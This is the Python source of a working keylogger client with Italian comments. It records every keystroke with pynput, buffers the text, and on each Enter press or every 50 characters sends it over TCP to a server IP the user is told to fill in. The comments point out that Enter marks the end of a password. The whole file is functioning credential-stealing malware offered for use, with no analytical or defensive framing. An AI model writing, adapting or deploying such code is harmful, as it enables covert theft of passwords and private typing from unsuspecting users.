# keylogger_client.py
import socket
import threading
from pynput.keyboard import Key, Listener

# --- CONFIGURAZIONE ---
IP_SERVER = "127.0.0.1"   # CAMBIA QUESTO CON L'IP DEL SERVER
PORTA_SERVER = 12345
BUFFER_SIZE = 50          # Invia i dati ogni 50 caratteri digitati

# Variabile globale per accumulare i tasti
log_buffer = ""

def send_data(data):
    """
    Funzione che crea un socket, invia i dati e chiude.
    """
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.connect((IP_SERVER, PORTA_SERVER))
            s.sendall(data.encode('utf-8'))
    except ConnectionRefusedError:
        # Se il server è spento, non fare nulla (evita di crashare)
        pass
    except Exception as e:
        print(f"Errore invio: {e}")

def on_press(key):
    global log_buffer
    
    # 1. Pulizia e formattazione del tasto
    k = ""
    try:
        k = str(key).replace("'", "")
    except:
        pass

    # Gestione caratteri speciali per leggibilità
    if key == Key.space:
        k = " "
    elif key == Key.enter:
        k = " [ENTER]\n"
    elif key == Key.backspace:
        k = " [BS] "
    elif str(key).startswith("Key."):
        k = "" # Ignoriamo shift, ctrl, ecc per pulizia, o puoi loggarli se vuoi

    # Aggiungi al buffer
    log_buffer += k

    # 2. LOGICA DI INVIO (Il cuore dell'unione)
    # Se il buffer è pieno O se l'utente preme invio (fine di una password/frase)
    if len(log_buffer) >= BUFFER_SIZE or key == Key.enter:
        # Creiamo un thread separato per l'invio per non bloccare la digitazione
        threading.Thread(target=send_data, args=(log_buffer,)).start()
        
        # Svuotiamo il buffer
        log_buffer = ""

def on_release(key):
    if key == Key.esc:
        return False # Ferma il keylogger

# Avvio
print("[*] Keylogger avviato in background...")
with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()